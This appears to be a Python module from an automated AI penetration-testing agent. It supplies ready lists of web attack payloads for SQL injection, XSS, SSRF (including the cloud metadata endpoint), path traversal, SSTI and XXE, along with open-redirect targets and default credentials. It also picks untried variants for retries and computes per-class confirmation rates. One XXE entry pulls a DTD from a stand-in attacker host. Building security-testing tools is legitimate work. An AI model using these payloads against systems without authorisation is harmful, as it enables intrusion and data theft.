"""
pentagent.knowledge.techniques - biblioteca deterministica e offline de
variantes concretas de tecnica/payload por classe de vulnerabilidade
(Fase 27).

Nao substitui o LLM (que ainda adapta sintaxe/encoding ao alvo real), mas
da um CARDAPIO concreto de variantes conhecidas para duas coisas:

  1. reduzir alucinacao de payload generico desconectado do contexto real
     do achado (a lista aqui e so um ponto de partida testado, nao uma
     garantia de sucesso contra nenhum alvo especifico);
  2. alimentar o retry estruturado (Fase 25, `Orchestrator._apply_retry_note`)
     com uma SUGESTAO CONCRETA de proxima variante ainda nao tentada, em vez
     de so instruir "tente algo diferente" sem dizer o que - reduz a chance
     do agente martelar formas levemente reescritas do MESMO payload.

Mapeamento 100% por casamento de texto (sem chamada a LLM nem rede externa),
na mesma linha de `pentagent.knowledge.mitre`.
"""
from __future__ import annotations

import re
from typing import Dict, List, Optional

# Uma entrada por classe de vulnerabilidade; ordem reflete o que costuma
# testar primeiro/mais barato antes de variantes mais especificas de motor
# de banco/template engine.
TECHNIQUES: Dict[str, List[str]] = {
    "sqli": [
        "' OR '1'='1",
        "' OR '1'='1' -- -",
        "' UNION SELECT NULL-- -",
        "1' AND SLEEP(5)-- -",
        "1 AND 1=CONVERT(int,(SELECT @@version))--",
        "'; WAITFOR DELAY '0:0:5'--",
    ],
    "xss": [
        "<script>alert(1)</script>",
        "\"><svg onload=alert(1)>",
        "'><img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "<svg/onload=alert(String.fromCharCode(88,83,83))>",
    ],
    "ssrf": [
        "http://127.0.0.1/",
        "http://169.254.169.254/latest/meta-data/",
        "http://localhost:80/",
        "http://[::1]/",
        "http://0.0.0.0/",
        "file:///etc/passwd",
    ],
    "idor": [
        "incrementar/decrementar o ID do objeto em 1",
        "trocar o ID por um identificador de outro usuario conhecido",
        "remover o cabecalho/parametro de autorizacao e repetir a chamada",
        "trocar o metodo HTTP (GET<->POST<->PUT) mantendo o mesmo ID",
    ],
    "path_traversal": [
        "../../../../etc/passwd",
        "..%2f..%2f..%2fetc%2fpasswd",
        "....//....//....//etc/passwd",
        "/etc/passwd%00",
        "..\\..\\..\\windows\\win.ini",
    ],
    "ssti": [
        "{{7*7}}",
        "${7*7}",
        "#{7*7}",
        "{{config.items()}}",
        "{{self.__init__.__globals__}}",
    ],
    "xxe": [
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
        '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://ATTACKER/evil.dtd">%xxe;]>',
    ],
    "open_redirect": [
        "//evil.example.com",
        "/\\evil.example.com",
        "https:evil.example.com",
    ],
    "default_credential": [
        "admin:admin", "admin:password", "root:root", "admin:123456",
    ],
}

# Sinonimos/variacoes de texto (pt-br e en) que apontam para a mesma chave
# acima - casamento por substring, deliberadamente simples.
_ALIASES: Dict[str, str] = {
    "sql injection": "sqli", "sql-injection": "sqli", "injecao sql": "sqli",
    "cross-site scripting": "xss", "injecao de script": "xss",
    "server-side request forgery": "ssrf",
    "insecure direct object reference": "idor",
    "directory traversal": "path_traversal", "traversal": "path_traversal",
    "lfi": "path_traversal",
    "server-side template injection": "ssti",
    "xml external entity": "xxe",
    "redirecionamento": "open_redirect",
    "credencial padrao": "default_credential", "default account": "default_credential",
}


def _word_in(term: str, blob: str) -> bool:
    """`term` aparece em `blob` como palavra inteira, nao como substring
    dentro de outra palavra (ex.: "idor" NAO deve casar dentro de
    "servidor" - bug real encontrado ao classificar achados fora do
    vocabulario de ataque; corrigido aqui em vez de so no chamador, ja que
    qualquer uso futuro de `resolve_category` herda a mesma protecao)."""
    return re.search(r"(?<![a-z0-9])" + re.escape(term) + r"(?![a-z0-9])",
                     blob) is not None


def resolve_category(text: str) -> Optional[str]:
    """Casa um texto livre (categoria/titulo/objetivo/comando) com uma
    chave de `TECHNIQUES`. Mesma filosofia de normalizacao simples usada em
    `pentagent.knowledge.mitre.map_finding` - sem LLM, sem rede. Casamento
    por PALAVRA INTEIRA (ver `_word_in`), nao substring crua."""
    blob = (text or "").lower()
    for key in TECHNIQUES:
        if (_word_in(key, blob) or _word_in(key.replace("_", " "), blob)
                or _word_in(key.replace("_", "-"), blob)):
            return key
    for alias, key in _ALIASES.items():
        if _word_in(alias, blob):
            return key
    return None


def variants_for(category: str) -> List[str]:
    """Lista de variantes conhecidas para a categoria (vazia se desconhecida)."""
    return list(TECHNIQUES.get(category, []))


def next_variant(category: str, tried_text: str) -> Optional[str]:
    """Primeira variante da categoria que NAO aparece (como substring,
    case-insensitive) no texto ja tentado (comandos/objetivos anteriores).
    Deterministico - a mesma dupla (categoria, historico) sempre devolve a
    mesma sugestao. None se a categoria e desconhecida ou todas as
    variantes conhecidas ja foram tentadas."""
    tried_blob = (tried_text or "").lower()
    for v in TECHNIQUES.get(category, []):
        if v.lower() not in tried_blob:
            return v
    return None


# --------------------------------------------------------------------------- #
# Fase 29 (task): taxa de sucesso (precisao) do agente por classe de
# vulnerabilidade - reaproveita o MESMO `resolve_category` acima (sem
# duplicar logica de casamento de texto) para agrupar achados de QUALQUER
# run/engajamento pela classe de vulnerabilidade, e reporta quantos
# confirmaram de verdade vs quantos foram descartados como falso-positivo.
# Isso responde a uma pergunta diferente do pass@k do harness (eval/): nao
# "o agente resolve o desafio?", mas "quando o agente ALEGA achar algo numa
# certa classe, com que frequencia isso se confirma?" - util para apontar
# em quais classes o agente aluciona mais achados sem evidencia real.
_CATEGORY_LABELS: Dict[str, str] = {
    "sqli": "SQL Injection", "xss": "XSS", "ssrf": "SSRF", "idor": "IDOR",
    "path_traversal": "Path Traversal", "ssti": "SSTI", "xxe": "XXE",
    "open_redirect": "Open Redirect", "default_credential": "Credencial padrao",
}
OUTRO_CATEGORY = "outro"


def category_for_finding(finding) -> str:
    """Classe de vulnerabilidade de um achado (chave de `TECHNIQUES`, ou
    `OUTRO_CATEGORY` quando nenhuma classe conhecida casa). Tenta, nesta
    ordem, o campo estruturado `category` do achado, depois titulo+descricao
    (mesma heuristica de texto livre usada no retry estruturado)."""
    structured = str(getattr(finding, "category", "") or "")
    cat = resolve_category(structured)
    if cat:
        return cat
    blob = f"{structured} {getattr(finding, 'title', '')} "           f"{getattr(finding, 'description', '')}"
    cat = resolve_category(blob)
    return cat or OUTRO_CATEGORY


def category_label(category: str) -> str:
    """Rotulo legivel para exibicao (ex.: 'sqli' -> 'SQL Injection')."""
    return _CATEGORY_LABELS.get(category, category.replace("_", " ").title()
                               if category != OUTRO_CATEGORY else "Outro")


def category_stats(findings) -> Dict[str, Dict[str, object]]:
    """Agrupa `findings` (qualquer iteravel de `Finding`, de um run so ou
    de varios ja concatenados) por classe de vulnerabilidade e conta
    status. `confirmation_rate` = confirmados / (confirmados + descartados
    como falso_positivo) - acertos sobre o que JA foi decidido; achados
    ainda `candidato` (nunca verificados) ficam de fora do denominador para
    nao diluir a taxa com casos ainda em aberto. `None` quando nada nessa
    classe foi decidido ainda (so candidatos, ou zero achados)."""
    stats: Dict[str, Dict[str, object]] = {}
    for f in findings or []:
        cat = category_for_finding(f)
        row = stats.setdefault(cat, {
            "category": cat, "label": category_label(cat), "total": 0,
            "confirmado": 0, "falso_positivo": 0, "candidato": 0,
        })
        row["total"] += 1
        status = str(getattr(f, "status", "candidato") or "candidato")
        if status in ("confirmado", "falso_positivo", "candidato"):
            row[status] += 1
        else:
            row["candidato"] += 1
    for row in stats.values():
        decided = row["confirmado"] + row["falso_positivo"]
        row["confirmation_rate"] = (row["confirmado"] / decided
                                    if decided else None)
    return stats


def merge_category_stats(
        all_stats) -> Dict[str, Dict[str, object]]:
    """Soma varios dicionarios de `category_stats` (um por run) num unico
    agregado cross-run - usado pelo indice do viewer (Fase 35/29-task) para
    mostrar a precisao por classe no conjunto TODO de runs, nao so num run
    isolado. Recalcula `confirmation_rate` a partir dos totais somados
    (nunca faz media das taxas por run, que distorceria runs com poucos
    achados)."""
    merged: Dict[str, Dict[str, object]] = {}
    for stats in all_stats or []:
        for cat, row in (stats or {}).items():
            acc = merged.setdefault(cat, {
                "category": cat, "label": row.get("label", category_label(cat)),
                "total": 0, "confirmado": 0, "falso_positivo": 0, "candidato": 0,
            })
            for k in ("total", "confirmado", "falso_positivo", "candidato"):
                acc[k] += int(row.get(k, 0) or 0)
    for row in merged.values():
        decided = row["confirmado"] + row["falso_positivo"]
        row["confirmation_rate"] = (row["confirmado"] / decided
                                    if decided else None)
    return merged
